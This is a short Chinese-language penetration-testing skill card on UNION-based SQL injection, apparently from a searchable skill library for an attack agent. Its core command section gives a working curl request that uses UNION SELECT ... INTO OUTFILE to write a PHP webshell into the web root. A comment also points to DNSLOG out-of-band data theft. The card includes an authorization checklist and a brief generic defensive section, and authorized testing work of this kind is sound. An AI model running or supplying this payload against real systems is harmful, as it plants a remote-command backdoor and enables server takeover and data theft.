---
title: "SQL 注入：UNION 联合查询"
severity: high
product: ""
versions: ""
ports: ""
keywords: "sql,注入,union,联合查询,next-gen,appsec,sqli-union-impact,md,联合查询｜web应用安全·影响与组合阶段｜sql,——,危害升级与链式组合"
entry: "- 升级链每一步均有证据，最终危害可量化"
verified: false
sources: "HACKSEEK · next-gen/appsec/sqli-union-impact.md"
---

# SQL 注入：UNION 联合查询

> 域：Web应用安全 · 阶段：影响与组合 · 难度：入门
> 定位：SQL 注入：UNION 联合查询 —— 危害升级与链式组合

## 目标与场景
列数对齐后直接回显数据，是效率最高的注入取数方式；核心是快速确定列数与回显位。

## 前置条件
- 已获书面授权（目标/范围/时间窗）
- 工作目录可写，工具链可用（见核心命令）
- 记录每步输出到现场记录文件

## 操作步骤
1. 核对授权范围与本条技能的适用性
2. 准备环境与目标信息（前置条件逐项确认）
3. 按核心命令从轻到重逐条执行，观察输出
4. 按验证方法确认效果，失败查『常见失败与修正』

## 核心命令
```bash
# 回显位写 webshell（需 secure_file_priv 允许）
curl -s "http://target/item?id=-1 UNION SELECT 1,'<?php system($_GET[0]);?>',3 INTO OUTFILE '/var/www/html/x.php'-- -"
# 出网组合：DNSLOG 带外取数（无回显场景）
```

## 验证方法
- 升级链每一步均有证据，最终危害可量化

## 常见失败与修正
- 编码/引号问题：Windows 命令注意单引号路径与 -gt/-eq 比较
- 网络受限：先探测出网与 DNS，再判断是否需要代理

## 防守视角（检测与加固）
- 对应攻击面收敛：最小权限 + 日志留存该类操作痕迹
- 对核心命令中的探测行为建立告警基线

## 关联检索
- 用 skill_search 检索：sqli-union
- 用 skill_search 检索：组合拳
- 用 skill_search 检索：横向
